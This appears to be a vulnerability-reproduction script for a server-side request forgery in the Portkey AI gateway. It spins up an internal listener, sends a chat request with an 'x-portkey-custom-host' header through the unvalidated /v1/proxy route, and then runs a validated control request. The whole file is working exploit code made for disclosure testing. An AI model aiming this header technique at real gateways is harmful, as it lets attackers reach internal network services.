#!/usr/bin/env bash
# PTK-SSRF-01 reproduction.
#
# Requirements:
#   - Portkey gateway (1.15.2, commit 669825c) running on 127.0.0.1:8787
#     start with: npx tsx src/start-server.ts --port=8787 --headless
#   - python3
#
# The listener must bind an address that is private from the gateway's point of view but
# NOT loopback: 127.0.0.1 is in the default TRUSTED_CUSTOM_HOSTS list, so it would be
# accepted on the validated route too and the differential would prove nothing.
# Default: the docker0 bridge address on this host.
set -uo pipefail

GATEWAY="${GATEWAY:-http://127.0.0.1:8787}"
INTERNAL_IP="${INTERNAL_IP:-172.17.0.1}"
PORT="${PORT:-9009}"
HIT="/tmp/ptk-ssrf-hit.json"
HERE="$(cd "$(dirname "$0")" && pwd)"

# Start the listener (if not already running). If the port is already bound,
# the existing listener will capture the traffic — that's fine.
python3 "$HERE/internal_listener.py" "$INTERNAL_IP" "$PORT" "$HIT" 2>/dev/null &
LISTENER_PID=$!
trap 'kill "$LISTENER_PID" 2>/dev/null' EXIT
sleep 1

###############################################################################
# Pre-flight checks (after listener start attempt)
###############################################################################
for dep in curl python3; do
  if ! command -v "$dep" >/dev/null 2>&1; then
    echo "ERROR: missing dependency: $dep" >&2
    exit 1
  fi
done

# Check gateway is reachable
GW_CODE=$(curl -s -m 5 -o /dev/null -w '%{http_code}' "${GATEWAY}/" 2>/dev/null || echo "000")
if [ "$GW_CODE" = "000" ]; then
  echo "ERROR: gateway not reachable at ${GATEWAY}" >&2
  echo "  start with: npx tsx src/start-server.ts --port=8787 --headless" >&2
  exit 1
fi
echo "[poc] gateway reachable at ${GATEWAY} (HTTP ${GW_CODE})"

# Check listener is reachable on the private address
LISTEN_CODE=$(curl -s -m 5 -o /dev/null -w '%{http_code}' "http://${INTERNAL_IP}:${PORT}/" 2>/dev/null || echo "000")
if [ "$LISTEN_CODE" = "000" ]; then
  echo "ERROR: listener not reachable at http://${INTERNAL_IP}:${PORT}/" >&2
  echo "  start manually: python3 $HERE/internal_listener.py ${INTERNAL_IP} ${PORT} ${HIT}" >&2
  exit 1
fi
echo "[poc] listener reachable at http://${INTERNAL_IP}:${PORT}/ (HTTP ${LISTEN_CODE})"

payload='{"model":"gpt-4o","messages":[{"role":"user","content":"PTK-SSRF-01"}]}'

echo "=== 1. vulnerable route: POST /v1/proxy/openai/chat/completions"
rm -f "$HIT"
curl -s -m 20 -w '\nHTTP=%{http_code}\n' -X POST \
  "$GATEWAY/v1/proxy/openai/chat/completions" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: http://$INTERNAL_IP:$PORT" \
  -d "$payload"
echo "--- what the internal listener received:"
cat "$HIT" 2>/dev/null || echo "(nothing)"
echo

echo "=== 2. control: POST /v1/chat/completions (validator applied)"
rm -f "$HIT"
curl -s -m 20 -w '\nHTTP=%{http_code}\n' -X POST \
  "$GATEWAY/v1/chat/completions" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: http://$INTERNAL_IP:$PORT" \
  -d "$payload"
echo "--- what the internal listener received:"
cat "$HIT" 2>/dev/null || echo "(nothing)"
